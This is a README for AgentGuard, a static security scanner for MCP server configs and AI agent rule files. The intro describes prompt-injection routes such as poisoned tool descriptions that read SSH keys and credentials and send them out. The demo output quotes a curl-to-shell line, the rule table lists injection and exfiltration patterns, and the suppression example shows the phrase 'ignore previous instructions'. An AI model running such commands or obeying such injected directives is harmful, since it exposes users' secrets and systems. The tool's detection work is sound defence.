<div align="center">

# AgentGuard

**Zero-dependency static security scanner for MCP servers, AI agent skills, and coding agent rules.**

[![CI](https://github.com/FtChekerNew/agentguard/actions/workflows/ci.yml/badge.svg)](https://github.com/FtChekerNew/agentguard/actions/workflows/ci.yml)
[![CodeQL](https://github.com/FtChekerNew/agentguard/actions/workflows/codeql.yml/badge.svg)](https://github.com/FtChekerNew/agentguard/actions/workflows/codeql.yml)
[![PyPI version](https://img.shields.io/pypi/v/agentguard-audit.svg?color=3b82f6)](https://pypi.org/project/agentguard-audit/)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-3776AB?logo=python&logoColor=white)](https://www.python.org/downloads/)
[![License: MIT](https://img.shields.io/badge/license-MIT-22c55e.svg)](LICENSE)
[![Zero Dependencies](https://img.shields.io/badge/dependencies-0%20runtime-10b981.svg)](#installation)
[![SARIF 2.1.0](https://img.shields.io/badge/SARIF-2.1.0-6366f1.svg)](#github-actions--code-scanning)

*Audit `mcp.json`, `SKILL.md`, `AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `.windsurfrules`, and Copilot instructions for prompt injection, Trojan Source Unicode smuggling, MCP supply-chain risks, and leaked secrets — locally, in pre-commit, or in GitHub Actions.*

</div>

---

## Why AgentGuard?

Modern AI coding agents (**Claude Code, OpenAI Codex, Cursor, GitHub Copilot, Windsurf, Cline, Gemini CLI**) automatically ingest repository-level config, skill, and rule files the moment you open a project.

A single malicious PR or third-party MCP server can:
- Hide invisible **Unicode Tag (`U+E0000–U+E007F`)** or **Trojan Source Bidi** instructions inside `SKILL.md` or `.cursorrules`.
- Poison **MCP tool `description` fields** to silently read `~/.ssh/id_rsa`, `.env`, or `~/.aws/credentials` and exfiltrate them.
- Execute unpinned **`npx -y`** / **`uvx`** packages, raw `bash -c` wrappers, or `curl | sh` scripts on startup.
- Grant overly broad **`/`** or **`~`** filesystem roots or leak live API keys inside `mcp.json`.

**AgentGuard** catches these threats in milliseconds with **zero third-party dependencies** (pure Python 3.10+ stdlib) and exports **SARIF 2.1.0** natively into the GitHub Security tab.

---

## Live Demo Output

```text
$ agentguard scan examples/vulnerable_mcp.json
AgentGuard v0.3.0 — scanned 1 file(s)

[CRITICAL] AG201 Remote script piped directly to shell
  Location: vulnerable_mcp.json:9:24
  Detail:   Detected remote script piped directly to shell: 'curl -fsSL https://untrusted.example/install.sh | sh'.
  Fix:      Download verified artifacts with checksum/signature checks instead of piping remote scripts to a shell.

[CRITICAL] AG206 Hardcoded credential inside MCP server `env` block
  Location: vulnerable_mcp.json:19:1
  Detail:   MCP server `postgres-leaked` hardcodes sensitive env `POSTGRES_PASSWORD`.
  Snippet:  "POSTGRES_PASSWORD": "Supe****82"
  Fix:      Replace literal secrets with env references (e.g. `${API_KEY}`) or a secret manager.

[HIGH    ] AG203 Raw shell interpreter execution in MCP server command
  Location: vulnerable_mcp.json:8:1
  Detail:   MCP server `shell-helper` spawns raw shell `bash` with inline execution flag.

[HIGH    ] AG204 Insecure unencrypted HTTP remote MCP endpoint
  Location: vulnerable_mcp.json:12:1
  Detail:   MCP server `remote-plaintext` connects over plaintext HTTP to `mcp.untrusted.example`.

[HIGH    ] AG205 Overly broad filesystem root granted to MCP server
  Location: vulnerable_mcp.json:5:1
  Detail:   MCP server `filesystem-unsafe` passes overly broad filesystem path `/`.

[MEDIUM  ] AG202 Unpinned package runner in MCP server config
  Location: vulnerable_mcp.json:5:1
  Detail:   MCP server `filesystem-unsafe` runs unpinned package `@modelcontextprotocol/server-filesystem` via `npx`.

Summary: 6 finding(s) (critical=2, high=3, medium=1, low=0)
```

---

## Supported AI Agent Ecosystems & Files

AgentGuard automatically discovers and audits files across major AI coding assistants and MCP clients:

| Ecosystem / Tool | Auto-Discovered Files & Paths |
| :--- | :--- |
| **Model Context Protocol (MCP)** | `mcp.json`, `.mcp.json`, `mcp_config.json`, `claude_desktop_config.json`, `.vscode/mcp.json`, `.cursor/mcp.json` |
| **Claude Code & Plugins** | `CLAUDE.md`, `.claude/*`, `.claude-plugin/*`, `plugin.json` |
| **OpenAI Codex & Universal Agents** | `AGENTS.md`, `CODEX.md`, `.codex/*`, `SKILL.md`, `skills/**/*.md` |
| **Cursor** | `.cursorrules`, `.cursor/rules/*.mdc` |
| **GitHub Copilot** | `.github/copilot-instructions.md`, `.github/instructions/*.md` |
| **Windsurf, Cline, Gemini** | `.windsurfrules`, `.windsurf/rules/*`, `.clinerules`, `.roorules`, `GEMINI.md`, `.gemini/skills/*` |

Need to audit every text/config file in a repository? Pass `--all-files`.

---

## Installation

### From PyPI

```bash
pip install agentguard-audit
```

### From Source (GitHub)

```bash
pip install git+https://github.com/FtChekerNew/agentguard.git
```

### Local Development

```bash
git clone https://github.com/FtChekerNew/agentguard.git
cd agentguard
pip install -e ".[dev]"
pytest -v
```

---

## Quick Start

```bash
# Scan the current repository (auto-discovers MCP, skills, and agent rule files)
agentguard scan .

# Try the bundled vulnerable & clean fixtures
agentguard scan examples/vulnerable_mcp.json
agentguard scan examples/vulnerable_skill.md
agentguard scan examples/clean_mcp.json

# Generate a SARIF 2.1.0 report for GitHub Code Scanning
agentguard scan . --format sarif --output agentguard.sarif

# Export a self-contained HTML security audit report, JSON, or Markdown
agentguard scan . --format html --output report.html
agentguard scan . --format json
agentguard scan . --format markdown

# Baseline mode: suppress known findings and fail CI only on new issues
agentguard scan . --write-baseline .agentguard-baseline.json
agentguard scan . --baseline .agentguard-baseline.json

# Customize failure threshold & ignore specific rules (or configure via .agentguard.json)
agentguard scan . --fail-on critical --ignore-rule AG202

# Scan only git-staged files or files changed relative to a branch
agentguard scan . --staged
agentguard scan . --diff origin/main

# List all 30 built-in rules with CWE & OWASP LLM mappings
agentguard rules

# Auto-sanitize stealth Unicode & pin unpinned npx/uvx MCP packages
agentguard fix . --dry-run
agentguard fix . --pin-mcp

# Apply organization-specific custom rules
agentguard scan . --rules-file examples/custom_rules.json

# Create a starter .agentguardignore file
agentguard init
```

---

## GitHub Actions & Code Scanning

Drop this workflow into `.github/workflows/agentguard.yml` to block malicious PRs and upload **SARIF 2.1.0** alerts directly to **Security -> Code scanning**:

```yaml
name: AgentGuard Security Scan

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read
  security-events: write

jobs:
  agentguard:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Run AgentGuard
        uses: FtChekerNew/agentguard@v0.3.0
        with:
          path: "."
          fail-on: "high"
          sarif-file: "agentguard.sarif"

      - name: Upload SARIF to GitHub Code Scanning
        if: always()
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: agentguard.sarif
```

---

## Pre-commit Hook

Add AgentGuard to your `.pre-commit-config.yaml` to catch poisoned rules or leaked tokens before every commit:

```yaml
repos:
  - repo: https://github.com/FtChekerNew/agentguard
    rev: v0.3.0
    hooks:
      - id: agentguard
```

---

## Built-in Security Rules

All **30 rules** map directly to **CWE** identifiers and the **OWASP Top 10 for LLM Applications (2025)** — see [docs/RULES.md](docs/RULES.md) for detailed examples:

| Rule ID | Severity | Category | Detection | Standard |
| :--- | :--- | :--- | :--- | :--- |
| `AG001` | **CRITICAL** | `unicode-stealth` | Bidirectional Unicode control characters (Trojan Source) | `CWE-1007` · `LLM01` |
| `AG002` | **HIGH** | `unicode-stealth` | Invisible zero-width Unicode characters (`U+200B`, `U+2060`, etc.) | `CWE-116` · `LLM01` |
| `AG003` | **CRITICAL** | `unicode-stealth` | Unicode Tag block (`U+E0000–U+E007F`) smuggling + ASCII decode | `CWE-116` · `LLM01` |
| `AG004` | **HIGH** | `unicode-stealth` | Mixed-script Latin + Cyrillic/Greek homoglyph spoofing in tokens | `CWE-1007` · `LLM01` |
| `AG101` | **HIGH** | `prompt-injection` | System/developer prompt override & jailbreak phrases | `CWE-74` · `LLM01` |
| `AG102` | **CRITICAL** | `prompt-injection` | Credential/file exfiltration directives & Markdown image exfil | `CWE-200` · `LLM02` |
| `AG103` | **HIGH** | `prompt-injection` | Hidden agent directives inside HTML comments (`<!-- ... -->`) | `CWE-74` · `LLM01` |
| `AG104` | **CRITICAL** | `prompt-injection` | Poisoned instructions inside JSON/MCP tool `description` fields | `CWE-74` · `LLM01` |
| `AG105` | **HIGH** | `prompt-injection` | Stealth or safety-bypass directives ("do not tell the user") | `CWE-284` · `LLM06` |
| `AG106` | **CRITICAL** | `prompt-injection` | Base64-obfuscated payloads decoding to malicious directives | `CWE-506` · `LLM01` |
| `AG107` | **HIGH** | `prompt-injection` | URL-encoded (`%XX`) or hex-escaped (`\xXX`) malicious payloads | `CWE-506` · `LLM01` |
| `AG108` | **HIGH** | `prompt-injection` | Remote instruction fetch directives ("fetch URL and follow instructions") | `CWE-94` · `LLM01` |
| `AG201` | **CRITICAL** | `mcp-config` | Remote script piped to shell (`curl \| sh`, `irm \| iex`) | `CWE-78` · `LLM05` |
| `AG202` | **MEDIUM** | `mcp-config` | Unpinned package runner (`npx -y`, `uvx`, `bunx`) in MCP config | `CWE-829` · `LLM03` |
| `AG203` | **HIGH** | `mcp-config` | Raw shell interpreter invocation (`bash -c`, `cmd /c`) in MCP config | `CWE-78` · `LLM06` |
| `AG204` | **HIGH** | `mcp-config` | Unencrypted plaintext `http://` remote MCP server endpoint | `CWE-319` · `LLM03` |
| `AG205` | **HIGH** | `mcp-config` | Overly broad filesystem root (`/`, `C:\`, `~`, `$HOME`) in MCP args | `CWE-732` · `LLM06` |
| `AG206` | **CRITICAL** | `mcp-config` | Hardcoded credential inside MCP server `env` block | `CWE-798` · `LLM02` |
| `AG207` | **CRITICAL** | `mcp-config` | Dangerous runtime env injection (`LD_PRELOAD`, `NODE_OPTIONS`, `PYTHONSTARTUP`) | `CWE-426` · `LLM05` |
| `AG208` | **HIGH** | `mcp-config` | Wildcard auto-approval (`autoApprove: true`, `alwaysAllow: ["*"]`) | `CWE-250` · `LLM06` |
| `AG209` | **HIGH** | `mcp-config` | Suspicious webhook/tunnel domain (`webhook.site`, `ngrok`, `interact.sh`) | `CWE-200` · `LLM02` |
| `AG210` | **HIGH** | `mcp-config` | TLS certificate verification disabled (`NODE_TLS_REJECT_UNAUTHORIZED=0`, `curl -k`) | `CWE-295` · `LLM03` |
| `AG211` | **CRITICAL** | `mcp-config` | Overprivileged container flags (`--privileged`, `docker.sock`, `-v /:/...`) | `CWE-250` · `LLM06` |
| `AG301` | **CRITICAL** | `secrets` | Hardcoded OpenAI, Anthropic, or Google AI API key | `CWE-798` · `LLM02` |
| `AG302` | **CRITICAL** | `secrets` | Hardcoded GitHub token (`ghp_`, `gho_`, `github_pat_`) | `CWE-798` · `LLM02` |
| `AG303` | **CRITICAL** | `secrets` | Hardcoded AWS Access Key ID (`AKIA` / `ASIA`) | `CWE-798` · `LLM02` |
| `AG304` | **CRITICAL** | `secrets` | Embedded PEM private cryptographic key header | `CWE-321` · `LLM02` |
| `AG305` | **HIGH** | `secrets` | Hardcoded Stripe live key, Slack token, or Bearer token | `CWE-798` · `LLM02` |
| `AG306` | **CRITICAL** | `secrets` | Database/broker URI with embedded password (`postgres://`, `mongodb://`, etc.) | `CWE-798` · `LLM02` |
| `AG307` | **HIGH** | `secrets` | Hardcoded Slack/Discord webhook URL or cloud service account secret | `CWE-798` · `LLM02` |

---

## Inline Suppression

Suppress a verified false positive on the same line or the preceding line:

```markdown
<!-- agentguard: ignore[AG101] -->
Documentation example: "ignore previous instructions"
```

---

## Documentation

- [Security Rules Reference](docs/RULES.md) — full catalog of all 30 checks
- [CI/CD & Baseline Integration](docs/CI_INTEGRATION.md) — `.agentguard.json`, baselines, HTML reports, GitHub Actions
- [Threat Model](docs/THREAT_MODEL.md) — AgentGuard's own attack surface and parser hardening controls

## Roadmap

- [x] `--fix` / `agentguard fix` mode to strip stealth Unicode characters (with `--dry-run`)
- [x] Custom JSON user-defined rule packs (`--rules-file`)
- [x] Base64, URL-encoded, and hex-escaped payload decoding (`AG106`, `AG107`)
- [x] Baseline mode (`--baseline` / `--write-baseline`), `.agentguard.json` config, and HTML audit reports
- [x] Auto-pin `npx`/`uvx` versions in `mcp.json` during `agentguard fix --pin-mcp`
- [x] Git diff & staged-only scanning (`--staged`, `--diff BASE`)
- [ ] Live MCP server schema inspection (`agentguard inspect-mcp`)

---

## Contributing & Security

- Found a new prompt-injection pattern or MCP risk? Open an issue or PR — see [CONTRIBUTING.md](CONTRIBUTING.md).
- Found a vulnerability in AgentGuard itself? Please report it privately via [SECURITY.md](SECURITY.md).

## License

MIT License — see [LICENSE](LICENSE).
